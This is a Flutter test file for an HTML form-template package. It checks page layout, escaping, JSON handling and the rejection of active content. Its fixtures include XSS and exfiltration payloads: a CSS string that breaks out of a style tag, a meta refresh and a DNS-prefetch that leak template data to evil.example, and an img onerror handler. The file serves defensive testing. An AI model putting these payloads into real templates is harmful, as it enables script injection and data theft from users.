import 'package:flutter_test/flutter_test.dart';
import 'package:super_app_forms/super_app_forms.dart';

const _template = FormTemplate(
  miniAppId: 'hr',
  key: 'leave-request',
  name: 'Leave <request>',
  html: '<h1>{{name}}</h1>',
  css: 'h1{color:red}</style><script>x</script>',
  page: FormPageSetup(
    size: FormPageSize.a5,
    orientation: FormOrientation.landscape,
    marginMm: 10,
  ),
  direction: FormDirection.rtl,
);

void main() {
  test('wraps the body with page size, direction and content policy', () {
    final doc = FormDocument.build(
      _template,
      data: {'name': 'Taha'},
      language: 'ar',
    );
    expect(doc.html, startsWith('<!DOCTYPE html><html lang="ar" dir="rtl">'));
    expect(doc.html, contains('@page{size:210mm 148mm;margin:0}'));
    expect(
      doc.html,
      contains('@media screen{html{width:210mm}body{padding:10mm}}'),
    );
    expect(doc.html, isNot(contains('viewport')));
    expect(doc.html, contains(FormDocument.contentSecurityPolicy));
    expect(doc.html, contains('<title>Leave &lt;request&gt;</title>'));
    expect(doc.html, contains('<body><h1>Taha</h1></body>'));
  });

  test('template CSS cannot close the style element', () {
    final doc = FormDocument.build(_template);
    expect(doc.html, isNot(contains('</style><script>')));
    expect(doc.html, contains(r'<\/style><script>'));
  });

  test('margins in CSS when asked', () {
    final doc = FormDocument.build(_template, margins: true);
    expect(doc.html, contains('margin:10mm}'));
  });

  test('reports missing data', () {
    expect(FormDocument.build(_template).missing, {'name'});
  });

  test('rules refuse scripts, handlers and bad keys', () {
    final problems = FormTemplateRules.problems(
      _template.copyWith(
        key: 'Bad Key',
        html: '<script>x</script><b onclick="x">{{#if a}}',
      ),
    );
    expect(problems, hasLength(4));
    expect(FormTemplateRules.problems(_template), isEmpty);
  });

  test('navigation, links and handlers are refused, also when printing', () {
    for (final html in [
      '<meta http-equiv="refresh" content="0;url=https://evil.example/?n={{name}}">',
      '<link rel="dns-prefetch" href="//{{name}}.evil.example">',
      '<a href="https://evil.example">x</a>',
      '<img/onerror=alert(1) src=x>',
      '<base href="https://evil.example/">',
    ]) {
      final template = _template.copyWith(html: html, css: '');
      expect(FormTemplateRules.activeContent(html, ''), isNotEmpty, reason: html);
      expect(
        () => FormDocument.build(template),
        throwsA(isA<FormTemplateException>()),
        reason: html,
      );
    }
    expect(FormTemplateRules.activeContent('<abbr>a</abbr><p class="x">', ''), isEmpty);
  });

  group('json', () {
    test('template round trip', () {
      final back = FormTemplate.fromJson(_template.toJson());
      expect(back.toJson(), _template.toJson());
      expect(back.page.widthMm, 210);
      expect(back.page.heightMm, 148);
    });

    test('library merge replaces only the synced mini apps', () {
      const old = FormLibrary(
        revision: '1',
        miniAppIds: ['finance', 'hr'],
        templates: [
          FormTemplate(miniAppId: 'hr', key: 'a', name: 'A', html: ''),
          FormTemplate(miniAppId: 'finance', key: 'b', name: 'B', html: ''),
        ],
        variables: [FormVariable(key: 'x', value: '1')],
      );
      const update = FormLibrary(
        revision: '2',
        miniAppIds: ['hr'],
        templates: [
          FormTemplate(miniAppId: 'hr', key: 'c', name: 'C', html: ''),
        ],
        variables: [FormVariable(key: 'y', value: '2')],
      );
      final merged = old.merge(update);
      expect(merged.revision, '2');
      expect(merged.templates.map((t) => t.key), ['b', 'c']);
      expect(merged.variables.single.key, 'y');
      expect(merged.miniAppIds, ['finance', 'hr']);
      expect(merged.template('hr', 'c')?.name, 'C');
      expect(merged.template('hr', 'a'), isNull);
    });

    test('disabled templates are not found', () {
      const library = FormLibrary(
        templates: [
          FormTemplate(
            miniAppId: 'hr',
            key: 'a',
            name: 'A',
            html: '',
            enabled: false,
          ),
        ],
      );
      expect(library.template('hr', 'a'), isNull);
      expect(
        FormLibrary.fromJson(library.toJson()).templates.single.enabled,
        isFalse,
      );
    });

    test('tolerates junk', () {
      expect(FormLibrary.fromJson(null).isEmpty, isTrue);
      expect(FormLibrary.fromJson({'templates': 3}).isEmpty, isTrue);
      expect(FormPageSetup.fromJson({'size': 'nope'}).size, FormPageSize.a4);
    });
  });
}
